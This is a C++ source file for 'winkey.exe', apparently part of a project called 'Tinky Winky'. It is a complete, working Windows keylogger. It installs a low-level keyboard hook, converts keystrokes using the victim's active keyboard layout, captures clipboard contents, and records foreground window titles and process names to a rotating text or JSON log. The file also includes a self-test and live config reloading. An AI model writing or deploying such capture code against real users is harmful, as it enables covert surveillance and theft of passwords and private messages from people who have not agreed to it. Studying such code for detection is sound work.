// Tinky Winky - winkey.exe (C++)
//
// Contents:
//   key_rule / kKeyRules / find_key     the token table
//   convert_key          ToUnicodeEx with the foreground layout, dead keys consumed
//   key_display_name     printable character or system name, for combos
//   image_path_of / account_of          foreground process identity
//   keylogger::run             window, hook, timers, message loop
//   keylogger::handle_key      classify -> filter -> convert -> append
//   keylogger::context_muted   cached foreground check, refresh on change
//   keylogger::flush_current / write_queue / write_block   memory -> disk
//   keylogger::write_json_record  escaped JSON-lines output
//   keylogger::reload          live tinky.ini reload
//   keylogger::run_self_test   synthetic keystrokes through the real pipeline
//
// Low level keyboard hook. Runs inside the interactive session, tracks the
// foreground window and appends keystrokes to a locale-aware log.
//
// The callback runs under LowLevelHooksTimeout - Windows silently uninstalls a
// hook that takes too long - so it does no disk I/O (blocks are queued in memory
// and written by the timer) and refreshes the foreground context only when the
// foreground window changes. It is also noexcept: an exception must never unwind
// through user32.
#include "config.hpp"
#include "tinky.hpp"

#include <algorithm>
#include <deque>

namespace {

using namespace tinky;

constexpr std::size_t kQueueSlots  = 4;
constexpr std::size_t kBufferChars = 2048;
// Upper bound on one clipboard snapshot: a large copy must not exhaust memory
// or push the log far past max_size_kb.
constexpr std::size_t kClipboardMaxChars = 16384;
constexpr UINT        kFlushTimer  = 1;
constexpr UINT        kReloadTimer = 2;

class keylogger;

keylogger* g_active = nullptr;   // the static callbacks need an instance

template <class Fn>
void swallow(Fn&& fn) noexcept {
    try {
        fn();
    } catch (...) {
        // never unwind into user32
    }
}

struct key_rule {
    enum class kind { modifier, label };

    kind              type;
    UINT              vk;
    std::wstring_view name;
};

// One table describes every key logged as a token: adding a key is one line.
// Modifiers are only emitted when capture_modifiers is enabled.
constexpr key_rule kKeyRules[] = {
    { key_rule::kind::modifier, VK_SHIFT,     L"[SHIFT]"      },
    { key_rule::kind::modifier, VK_LSHIFT,    L"[SHIFT]"      },
    { key_rule::kind::modifier, VK_RSHIFT,    L"[SHIFT]"      },
    { key_rule::kind::modifier, VK_CONTROL,   L"[CTRL]"       },
    { key_rule::kind::modifier, VK_LCONTROL,  L"[CTRL]"       },
    { key_rule::kind::modifier, VK_RCONTROL,  L"[CTRL]"       },
    { key_rule::kind::modifier, VK_MENU,      L"[ALT]"        },
    { key_rule::kind::modifier, VK_LMENU,     L"[ALT]"        },
    { key_rule::kind::modifier, VK_RMENU,     L"[ALT]"        },
    { key_rule::kind::modifier, VK_LWIN,      L"[WIN]"        },
    { key_rule::kind::modifier, VK_RWIN,      L"[WIN]"        },
    { key_rule::kind::label,    VK_RETURN,    L"[ENTER]"      },
    { key_rule::kind::label,    VK_BACK,      L"[BACKSPACE]"  },
    { key_rule::kind::label,    VK_TAB,       L"[TAB]"        },
    { key_rule::kind::label,    VK_ESCAPE,    L"[ESC]"        },
    { key_rule::kind::label,    VK_DELETE,    L"[DELETE]"     },
    { key_rule::kind::label,    VK_INSERT,    L"[INSERT]"     },
    { key_rule::kind::label,    VK_HOME,      L"[HOME]"       },
    { key_rule::kind::label,    VK_END,       L"[END]"        },
    { key_rule::kind::label,    VK_PRIOR,     L"[PAGEUP]"     },
    { key_rule::kind::label,    VK_NEXT,      L"[PAGEDOWN]"   },
    { key_rule::kind::label,    VK_LEFT,      L"[LEFT]"       },
    { key_rule::kind::label,    VK_RIGHT,     L"[RIGHT]"      },
    { key_rule::kind::label,    VK_UP,        L"[UP]"         },
    { key_rule::kind::label,    VK_DOWN,      L"[DOWN]"       },
    { key_rule::kind::label,    VK_SNAPSHOT,  L"[PRINTSCREEN]"},
    { key_rule::kind::label,    VK_SCROLL,    L"[SCROLLLOCK]" },
    { key_rule::kind::label,    VK_PAUSE,     L"[PAUSE]"      },
    { key_rule::kind::label,    VK_APPS,      L"[MENU]"       },
    { key_rule::kind::label,    VK_CAPITAL,   L"[CAPSLOCK]"   },
    { key_rule::kind::label,    VK_NUMLOCK,   L"[NUMLOCK]"    }
};

const key_rule* find_key(DWORD vk) {
    const auto found = std::ranges::find(kKeyRules, vk, &key_rule::vk);
    return found != std::end(kKeyRules) ? &*found : nullptr;
}

std::optional<std::wstring> key_display_name(DWORD vk, DWORD scan, bool extended) {
    const UINT character = ::MapVirtualKeyW(vk, MAPVK_VK_TO_CHAR) & 0x7FFFu;
    if (character >= 32u) {
        return std::wstring(1, static_cast<wchar_t>(character));
    }
    wchar_t name[64] = {};
    LONG    param = static_cast<LONG>((scan & 0xFFu) << 16);
    if (extended) {
        param |= 0x01000000L;
    }
    return ::GetKeyNameTextW(param, name, static_cast<int>(std::size(name))) > 0
               ? std::optional<std::wstring>(name)
               : std::nullopt;
}

std::optional<std::wstring> image_path_of(DWORD pid) {
    handle process(::OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid));
    if (!process) {
        return std::nullopt;
    }
    std::wstring buffer(MAX_PATH * 2, L'\0');
    DWORD        size = static_cast<DWORD>(buffer.size());
    if (::QueryFullProcessImageNameW(process.get(), 0u, buffer.data(), &size) == FALSE) {
        return std::nullopt;
    }
    buffer.resize(size);
    return buffer;
}

std::optional<std::wstring> account_of(DWORD pid) {
    handle process(::OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid));
    if (!process) {
        return std::nullopt;
    }
    handle access_token;
    if (::OpenProcessToken(process.get(), TOKEN_QUERY, access_token.put()) == FALSE) {
        return std::nullopt;
    }
    ULONG_PTR info[64];
    DWORD     needed = 0;
    if (::GetTokenInformation(access_token.get(), TokenUser, info,
                              static_cast<DWORD>(sizeof(info)), &needed) == FALSE) {
        return std::nullopt;
    }
    const auto*  user = reinterpret_cast<const TOKEN_USER*>(info);
    wchar_t      name[256] = {};
    wchar_t      domain[256] = {};
    DWORD        name_len = static_cast<DWORD>(std::size(name));
    DWORD        domain_len = static_cast<DWORD>(std::size(domain));
    SID_NAME_USE kind{};
    if (::LookupAccountSidW(nullptr, user->User.Sid, name, &name_len, domain, &domain_len,
                            &kind) == FALSE) {
        return std::nullopt;
    }
    return std::wstring(name);
}

// Physical key state, not this thread's queue view: the hook converts keystrokes
// that belong to another window.
std::wstring convert_key(const KBDLLHOOKSTRUCT& info, HKL layout) {
    BYTE state[256] = {};
    if (::GetAsyncKeyState(VK_SHIFT) & 0x8000)   { state[VK_SHIFT] = 0x80; }
    if (::GetAsyncKeyState(VK_CONTROL) & 0x8000) { state[VK_CONTROL] = 0x80; }
    if (::GetAsyncKeyState(VK_MENU) & 0x8000)    { state[VK_MENU] = 0x80; }
    if (::GetAsyncKeyState(VK_LWIN) & 0x8000)    { state[VK_LWIN] = 0x80; }
    if (::GetAsyncKeyState(VK_RWIN) & 0x8000)    { state[VK_RWIN] = 0x80; }
    if (::GetAsyncKeyState(VK_CAPITAL) & 0x0001) { state[VK_CAPITAL] = 0x01; }
    if (::GetAsyncKeyState(VK_NUMLOCK) & 0x0001) { state[VK_NUMLOCK] = 0x01; }

    wchar_t   buffer[16] = {};
    const int produced = ::ToUnicodeEx(info.vkCode, info.scanCode, state, buffer,
                                       static_cast<int>(std::size(buffer)) - 1, 0u, layout);
    if (produced < 0) {
        // Dead key: consume it so it does not leak into the next character.
        wchar_t sink[8] = {};
        (void)::ToUnicodeEx(info.vkCode, info.scanCode, state, sink,
                            static_cast<int>(std::size(sink)), 0u, layout);
        return {};
    }
    return produced > 0 ? std::wstring(buffer, static_cast<std::size_t>(produced)) : std::wstring{};
}

UINT flush_interval_ms(DWORD flush_ms) {
    return static_cast<UINT>(std::max<DWORD>(flush_ms / 2u, 250u));
}

bool file_contains(const std::wstring& path, std::wstring_view needle) {
    handle file(::CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                              nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
    LARGE_INTEGER size{};
    if (!file || ::GetFileSizeEx(file.get(), &size) == FALSE || size.QuadPart <= 0 ||
        size.QuadPart > 8388608) {
        return false;
    }
    std::string raw(static_cast<std::size_t>(size.QuadPart), '\0');
    DWORD       read = 0;
    if (::ReadFile(file.get(), raw.data(), static_cast<DWORD>(raw.size()), &read, nullptr) == FALSE) {
        return false;
    }
    raw.resize(read);
    return text::from_utf8(raw).find(needle) != std::wstring::npos;
}

class keylogger {
public:
    keylogger(config cfg, std::wstring ini_path, bool verbose)
        : cfg_(std::move(cfg)), ini_path_(std::move(ini_path)), verbose_(verbose) {
        current_.text.reserve(kBufferChars);
        ini_stamp_ = paths::last_write_time(ini_path_);
    }

    ~keylogger() {
        if (hook_ != nullptr) {
            (void)::UnhookWindowsHookEx(hook_);
        }
        if (clipboard_registered_) {
            (void)::RemoveClipboardFormatListener(window_);
            clipboard_registered_ = false;
        }
        if (window_ != nullptr && ::IsWindow(window_) != FALSE) {
            (void)::DestroyWindow(window_);
        }
        g_active = nullptr;
    }

    keylogger(const keylogger&) = delete;
    keylogger& operator=(const keylogger&) = delete;

    int run() {
        if (!paths::ensure_parent_directory(cfg_.log_path)) {
            console::err(std::format(L"cannot create the log directory for {}", cfg_.log_path));
            return 1;
        }

        WNDCLASSEXW window_class{};
        window_class.cbSize        = static_cast<UINT>(sizeof(window_class));
        window_class.lpfnWndProc   = &keylogger::window_callback;
        window_class.hInstance     = ::GetModuleHandleW(nullptr);
        window_class.lpszClassName = kWindowClass;
        if (::RegisterClassExW(&window_class) == 0) {
            console::err(std::format(L"RegisterClassEx failed ({}).", ::GetLastError()));
            return 1;
        }

        g_active = this;
        const auto detach = on_scope_exit([]() noexcept { g_active = nullptr; });

        window_ = ::CreateWindowExW(0, kWindowClass, L"Tinky Winky", 0, 0, 0, 0, 0,
                                    HWND_MESSAGE, nullptr, window_class.hInstance, nullptr);
        if (window_ == nullptr) {
            console::err(std::format(L"CreateWindowEx failed ({}).", ::GetLastError()));
            return 1;
        }
        clipboard_registered_ = ::AddClipboardFormatListener(window_) != FALSE;
        (void)::SetConsoleCtrlHandler(&keylogger::console_callback, TRUE);

        stop_event_.reset(::CreateEventW(nullptr, TRUE, FALSE, kStopEvent));
        if (stop_event_) {
            watcher_.reset(::CreateThread(nullptr, 0, &keylogger::watch_stop, nullptr, 0, nullptr));
        }

        hook_ = ::SetWindowsHookExW(WH_KEYBOARD_LL, &keylogger::hook_callback,
                                    window_class.hInstance, 0);
        if (hook_ == nullptr) {
            if (clipboard_registered_) {
                (void)::RemoveClipboardFormatListener(window_);
                clipboard_registered_ = false;
            }
            console::err(std::format(L"SetWindowsHookEx failed ({}).", ::GetLastError()));
            return 1;
        }

        (void)::SetTimer(window_, kFlushTimer, flush_interval_ms(cfg_.flush_ms), nullptr);
        (void)::SetTimer(window_, kReloadTimer, 5000, nullptr);

        MSG message{};
        while (::GetMessageW(&message, nullptr, 0, 0) > 0) {
            (void)::TranslateMessage(&message);
            (void)::DispatchMessageW(&message);
        }

        if (clipboard_registered_) {
            (void)::RemoveClipboardFormatListener(window_);
            clipboard_registered_ = false;
        }
        (void)::UnhookWindowsHookEx(hook_);
        hook_ = nullptr;
        flush_current();
        write_queue();
        return 0;
    }

    // Drives the real capture pipeline with synthetic keystrokes. Writes to a
    // side file so the production log is never contaminated.
    int run_self_test() {
        const std::wstring production = cfg_.log_path;
        cfg_.log_path = production + L".selftest";
        (void)::DeleteFileW(cfg_.log_path.c_str());
        const auto restore = on_scope_exit([this, production]() noexcept {
            cfg_.log_path = production;
        });

        if (!paths::ensure_parent_directory(cfg_.log_path)) {
            console::out(L"self test: FAIL (cannot create the log directory)");
            return 1;
        }

        console::out(std::format(L"self test: log path {}", cfg_.log_path));
        static const UINT keys[] = { 'H', 'E', 'L', 'L', 'O',
                                     static_cast<UINT>(VK_RETURN),
                                     static_cast<UINT>(VK_BACK),
                                     static_cast<UINT>(VK_TAB) };
        for (const UINT vk : keys) {
            KBDLLHOOKSTRUCT event{};
            event.vkCode   = vk;
            event.scanCode = ::MapVirtualKeyW(vk, MAPVK_VK_TO_VSC);
            event.time     = ::GetTickCount();
            handle_key(event);
        }
        flush_current();
        write_queue();

        bool ok = file_contains(cfg_.log_path, L"hello[ENTER][BACKSPACE][TAB]");
        if (ok && cfg_.json_output) {
            ok = file_contains(cfg_.log_path, L"\"type\":\"keys\"") &&
                 file_contains(cfg_.log_path, L"\"text\":\"hello[ENTER][BACKSPACE][TAB]\"");
        }
        if (ok) {
            console::out(L"self test: PASS (context, conversion, buffering and log format)");
            (void)::DeleteFileW(cfg_.log_path.c_str());
            return 0;
        }
        console::out(L"self test: FAIL (expected 'hello[ENTER][BACKSPACE][TAB]')");
        return 1;
    }

private:
    struct block {
        std::wstring text;
        std::wstring title;
        std::wstring process;
        DWORD        pid = 0;
        SYSTEMTIME   when{};
    };

    struct context {
        HWND         hwnd = nullptr;
        DWORD        pid = 0;
        DWORD        thread = 0;
        bool         known = false;
        bool         muted = false;
        std::wstring title;
        std::wstring process;
        std::wstring user;
    };

    static LRESULT CALLBACK hook_callback(int code, WPARAM wparam, LPARAM lparam) {
        keylogger* self = g_active;
        if (code == HC_ACTION && self != nullptr &&
            (wparam == WM_KEYDOWN || wparam == WM_SYSKEYDOWN)) {
            self->on_key_down(*reinterpret_cast<const KBDLLHOOKSTRUCT*>(lparam));
        }
        return ::CallNextHookEx(self != nullptr ? self->hook_ : nullptr, code, wparam, lparam);
    }

    static LRESULT CALLBACK window_callback(HWND window, UINT message,
                                            WPARAM wparam, LPARAM lparam) {
        (void)lparam;
        switch (message) {
        case WM_CLIPBOARDUPDATE:
            swallow([&] {
                if (keylogger* self = g_active) {
                    self->handle_clipboard(window);
                }
            });
            return 0;
        case WM_TIMER:
            swallow([&] {
                keylogger* self = g_active;
                if (self == nullptr) {
                    return;
                }
                if (wparam == kFlushTimer) {
                    // A block ends when the user stops typing, not on a period.
                    if (!self->current_.text.empty() &&
                        (::GetTickCount() - self->last_input_) >= self->cfg_.flush_ms) {
                        self->flush_current();
                    }
                    self->write_queue();
                } else if (wparam == kReloadTimer) {
                    self->reload();
                }
            });
            return 0;
        case WM_CLOSE:
            (void)::DestroyWindow(window);
            return 0;
        case WM_DESTROY:
            swallow([&] {
                if (keylogger* self = g_active) {
                    self->flush_current();
                    self->write_queue();
                }
            });
            ::PostQuitMessage(0);
            return 0;
        default:
            break;
        }
        return ::DefWindowProcW(window, message, wparam, lparam);
    }

    static DWORD WINAPI watch_stop(LPVOID) {
        if (g_active == nullptr) {
            return 0;
        }
        (void)::WaitForSingleObject(g_active->stop_event_.get(), INFINITE);
        if (g_active->window_ != nullptr) {
            (void)::PostMessageW(g_active->window_, WM_CLOSE, 0, 0);
        }
        return 0;
    }

    static BOOL WINAPI console_callback(DWORD type) {
        if (type == CTRL_C_EVENT || type == CTRL_BREAK_EVENT || type == CTRL_LOGOFF_EVENT ||
            type == CTRL_SHUTDOWN_EVENT) {
            if (g_active != nullptr && g_active->window_ != nullptr) {
                (void)::PostMessageW(g_active->window_, WM_CLOSE, 0, 0);
            }
            return TRUE;
        }
        return FALSE;
    }

    void on_key_down(const KBDLLHOOKSTRUCT& info) noexcept {
        swallow([&] { handle_key(info); });
    }

    void handle_key(const KBDLLHOOKSTRUCT& info) {
        if (info.vkCode == VK_PROCESSKEY || context_muted()) {
            return;
        }
        if (const key_rule* rule = find_key(info.vkCode)) {
            if (rule->type == key_rule::kind::label || cfg_.capture_modifiers) {
                append(rule->name);
            }
            return;
        }
        if (info.vkCode >= VK_F1 && info.vkCode <= VK_F24) {
            append(std::format(L"[F{}]", info.vkCode - VK_F1 + 1));
            return;
        }

        const bool ctrl = (::GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
        const bool alt  = (::GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
        const bool win  = (::GetAsyncKeyState(VK_LWIN) & 0x8000) != 0 ||
                          (::GetAsyncKeyState(VK_RWIN) & 0x8000) != 0;

        // AltGr arrives as Ctrl+Alt; ToUnicode handles it, so "@" stays "@".
        if (ctrl != alt && !win) {
            if (const auto name = key_display_name(info.vkCode, info.scanCode,
                                                   (info.flags & LLKHF_EXTENDED) != 0)) {
                append(std::format(L"[{}+{}]", ctrl ? L"CTRL" : L"ALT", *name));
            }
            return;
        }

        HKL layout = ::GetKeyboardLayout(ctx_.thread);
        append(convert_key(info, layout != nullptr ? layout : ::GetKeyboardLayout(0)));
    }

    bool context_muted() {
        const HWND foreground = ::GetForegroundWindow();
        if (foreground != ctx_.hwnd || !ctx_.known) {
            flush_current();               // attribute the block to the old window
            refresh_context(foreground);
        }
        return ctx_.muted;
    }

    void handle_clipboard(HWND window) {
        if (::IsClipboardFormatAvailable(CF_UNICODETEXT) == FALSE) {
            return;
        }

        bool opened = false;
        for (int attempt = 0; attempt < 3; ++attempt) {
            if (::OpenClipboard(window) != FALSE) {
                opened = true;
                break;
            }
            ::Sleep(10);
        }
        if (!opened) {
            return;
        }

        const HGLOBAL handle = ::GetClipboardData(CF_UNICODETEXT);
        if (handle != nullptr) {
            const wchar_t* locked = static_cast<const wchar_t*>(::GlobalLock(handle));
            if (locked != nullptr) {
                const SIZE_T available = ::GlobalSize(handle) / sizeof(wchar_t);
                const SIZE_T limit =
                    (std::min)(available, static_cast<SIZE_T>(kClipboardMaxChars + 1));
                SIZE_T length = 0;
                while (length < limit && locked[length] != L'\0') {
                    ++length;
                }
                if (length > kClipboardMaxChars) {
                    length = kClipboardMaxChars;
                }

                if (length > 0) {
                    write_clipboard(std::wstring(locked, length));
                }
            }
            (void)::GlobalUnlock(handle);
        }
        (void)::CloseClipboard();
    }

    void refresh_context(HWND foreground) {
        std::wstring title;
        DWORD        pid = 0;
        DWORD        thread = 0;

        if (foreground != nullptr) {
            thread = ::GetWindowThreadProcessId(foreground, &pid);
            std::wstring buffer(512, L'\0');
            const int    length = ::GetWindowTextW(foreground, buffer.data(),
                                                   static_cast<int>(buffer.size()));
            if (length > 0) {
                buffer.resize(static_cast<std::size_t>(length));
                title = std::move(buffer);
                text::sanitize_in_place(title);
            }
        }

        std::wstring process, account;
        if (pid != 0) {
            if (const auto image = image_path_of(pid)) {
                process = paths::file_name(*image);
            }
            // Only when a user filter exists: LookupAccountSid can block for
            // seconds on a domain machine.
            if (!cfg_.ignore_users.empty()) {
                if (const auto name = account_of(pid)) {
                    account = *name;
                }
            }
        }

        ctx_.hwnd    = foreground;
        ctx_.pid     = pid;
        ctx_.thread  = thread;
        ctx_.known   = true;
        ctx_.title   = std::move(title);
        ctx_.process = std::move(process);
        ctx_.user    = std::move(account);
        ctx_.muted   = (!ctx_.process.empty() && cfg_.ignores_process(ctx_.process)) ||
                       (!ctx_.user.empty() && cfg_.ignores_user(ctx_.user)) ||
                       !cfg_.title_allowed(ctx_.title);
    }

    void append(std::wstring_view text) {
        if (text.empty()) {
            return;
        }
        if (current_.text.size() + text.size() + 1 > kBufferChars) {
            flush_current();
        }
        current_.text.append(text);
        last_input_ = ::GetTickCount();
    }

    void flush_current() {
        if (current_.text.empty()) {
            return;
        }
        if (queue_.size() >= kQueueSlots) {
            // Never write from the hook: dropping the oldest block is far
            // cheaper than losing the hook for the rest of the session.
            queue_.pop_front();
        }
        block item;
        item.text    = std::move(current_.text);
        item.title   = ctx_.title;
        item.process = ctx_.process;
        item.pid     = ctx_.pid;
        item.when    = text::local_now();
        queue_.push_back(std::move(item));

        current_.text.clear();
        current_.text.reserve(kBufferChars);
    }

    // One JSON object per record. Escapes are applied to every text field, so
    // titles and clipboard contents cannot break the JSON syntax.
    void write_json_record(const SYSTEMTIME& when, std::wstring_view type,
                           std::wstring_view title, std::wstring_view process,
                           DWORD pid, std::wstring_view text) {
        const std::wstring line = std::format(
            L"{{\"ts\":\"{}\",\"type\":\"{}\",\"title\":\"{}\",\"process\":\"{}\","
            L"\"pid\":{},\"text\":\"{}\"}}\r\n",
            text::json_timestamp(when), type, text::json_escape(title),
            text::json_escape(process), pid, text::json_escape(text));
        log_file(cfg_.log_path, cfg_.max_size_kb).append(line);
    }

    void write_clipboard(std::wstring_view text) {
        if (text.empty()) {
            return;
        }
        const HWND foreground = ::GetForegroundWindow();
        flush_current();               // pending keys belong to the old window
        refresh_context(foreground);
        if (ctx_.muted) {
            return;
        }
        const SYSTEMTIME when = text::local_now();
        const log_file log(cfg_.log_path, cfg_.max_size_kb);
        log.rotate_if_needed();

        if (cfg_.json_output) {
            write_json_record(when, L"clipboard", ctx_.title, ctx_.process, ctx_.pid, text);
            return;
        }

        const std::wstring date = text::format_date(when);
        const std::wstring time = text::format_time(when);
        const std::wstring header =
            ctx_.process.empty()
                ? std::format(L"[{} {}] - '{}' (pid {})\r\n", date, time, ctx_.title, ctx_.pid)
                : std::format(L"[{} {}] - '{}' ({}, pid {})\r\n", date, time, ctx_.title,
                              ctx_.process, ctx_.pid);

        log.append(header);
        log.append(L"[CLIPBOARD]: ");
        log.append(text);
        log.append(L"\r\n");
    }

    void write_block(const block& item) {
        const log_file log(cfg_.log_path, cfg_.max_size_kb);
        log.rotate_if_needed();
        if (cfg_.json_output) {
            write_json_record(item.when, L"keys", item.title, item.process, item.pid,
                              item.text);
            return;
        }
        const std::wstring date = text::format_date(item.when);
        const std::wstring time = text::format_time(item.when);
        const std::wstring header =
            item.process.empty()
                ? std::format(L"[{} {}] - '{}' (pid {})\r\n", date, time, item.title, item.pid)
                : std::format(L"[{} {}] - '{}' ({}, pid {})\r\n", date, time, item.title,
                              item.process, item.pid);

        log.append(header);
        log.append(item.text);
        log.append(L"\r\n");
    }

    void write_queue() {
        while (!queue_.empty()) {
            write_block(queue_.front());
            queue_.pop_front();
        }
    }

    void reload() {
        const auto stamp = paths::last_write_time(ini_path_);
        if (!stamp.has_value()) {
            return;
        }
        if (ini_stamp_.has_value() && *stamp == *ini_stamp_) {
            return;
        }
        config fresh = config::load(ini_path_);
        if (fresh.log_path != cfg_.log_path) {
            (void)paths::ensure_parent_directory(fresh.log_path);
        }
        cfg_       = std::move(fresh);
        ini_stamp_ = stamp;
        ctx_.known = false;               // filters may have changed
        if (verbose_) {
            console::out(L"configuration reloaded");
        }
        (void)::KillTimer(window_, kFlushTimer);
        (void)::SetTimer(window_, kFlushTimer, flush_interval_ms(cfg_.flush_ms), nullptr);
    }

    config                         cfg_;
    std::wstring                   ini_path_;
    std::optional<paths::fs::file_time_type> ini_stamp_;
    bool                           verbose_ = false;

    HWND   window_ = nullptr;
    HHOOK  hook_ = nullptr;
    bool   clipboard_registered_ = false;
    handle stop_event_;
    handle watcher_;

    block             current_;
    std::deque<block> queue_;
    DWORD             last_input_ = 0;
    context           ctx_;
};

}  // namespace

int wmain(int argc, wchar_t** argv) {
    using namespace tinky;

    std::wstring ini_path = paths::join(paths::module_directory(), kConfigName);
    bool         self_test = false;
    bool         verbose = false;

    for (int index = 1; index < argc; ++index) {
        const std::wstring_view argument = argv[index];
        if (argument == L"--config" && (index + 1) < argc) {
            ini_path = argv[++index];
        } else if (argument == L"--verbose") {
            verbose = true;
        } else if (argument == L"--self-test") {
            self_test = true;
        }
    }

    config cfg = config::load(ini_path);
    if (self_test) {
        keylogger logger(cfg, ini_path, false);
        return logger.run_self_test();
    }

    handle mutex(::CreateMutexW(nullptr, TRUE, kMutexName));
    if (!mutex) {
        return 1;
    }
    if (::GetLastError() == ERROR_ALREADY_EXISTS) {
        return 0;
    }

    try {
        keylogger logger(std::move(cfg), ini_path, verbose);
        return logger.run();
    } catch (const std::exception& error) {
        console::err(std::wstring(L"winkey failed: ") + text::from_utf8(error.what()));
        return 1;
    }
}


